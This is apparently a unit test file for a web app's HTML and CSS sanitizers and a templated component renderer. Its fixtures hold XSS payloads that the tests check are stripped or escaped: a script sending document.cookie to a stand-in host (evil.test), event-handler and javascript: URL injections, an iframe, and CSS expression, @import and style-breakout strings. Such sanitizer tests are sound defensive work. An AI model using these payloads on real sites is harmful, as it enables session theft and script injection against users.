import {
  CustomComponentRenderMode,
  renderParameterizedComponentHtml,
  sanitizeCssString,
  sanitizeInlineHtml,
} from '@darnozom/shared-types';

describe('HTML & CSS Sanitizer and Parameterized Puck Renderer', () => {
  it('strips script tags, event handlers, and javascript: URLs in inline mode', () => {
    const dirty = `
      <section class="hero" onclick="alert(1)">
        <h1>Welcome</h1>
        <script>fetch('https://evil.test?c=' + document.cookie)</script>
        <img src="https://cdn.example.com/banner.jpg" onerror="alert('xss')" />
        <a href="javascript:alert(2)">Bad Link</a>
        <a href="https://example.com/courses">Good Link</a>
        <iframe src="https://evil.test"></iframe>
      </section>
    `;

    const sanitized = sanitizeInlineHtml(dirty);
    expect(sanitized).toContain('<h1>Welcome</h1>');
    expect(sanitized).toContain('href="https://example.com/courses"');
    expect(sanitized).not.toContain('<script');
    expect(sanitized).not.toContain('<iframe');
    expect(sanitized).not.toContain('onclick');
    expect(sanitized).not.toContain('onerror');
    expect(sanitized).not.toContain('javascript:');
  });

  it('escapes interpolated {{fieldKey}} values so user prop values cannot inject markup', () => {
    const template = '<div class="box"><h2>{{title}}</h2><p>{{body}}</p></div>';
    const rendered = renderParameterizedComponentHtml(
      template,
      [
        { key: 'title', label: 'Title', type: 'text', defaultValue: 'Default' },
        { key: 'body', label: 'Body', type: 'textarea', defaultValue: 'Safe body' },
      ],
      {
        title: '<script>alert("xss")</script>Ramadan Program',
      },
      CustomComponentRenderMode.INLINE_SANITIZED
    );

    expect(rendered).toContain('&lt;script&gt;alert(&quot;xss&quot;)&lt;/script&gt;Ramadan Program');
    expect(rendered).toContain('<p>Safe body</p>');
    expect(rendered).not.toContain('<script>');
  });

  it('neutralizes CSS expressions, @import, and closing style breakouts', () => {
    const css = `.card { background: url(javascript:alert(1)); width: expression(alert(1)); } @import "https://evil.test/x.css"; </style><script>alert(1)</script>`;
    const safeCss = sanitizeCssString(css);
    expect(safeCss).not.toContain('javascript:');
    expect(safeCss).not.toContain('expression(');
    expect(safeCss).not.toContain('</style>');
  });
});
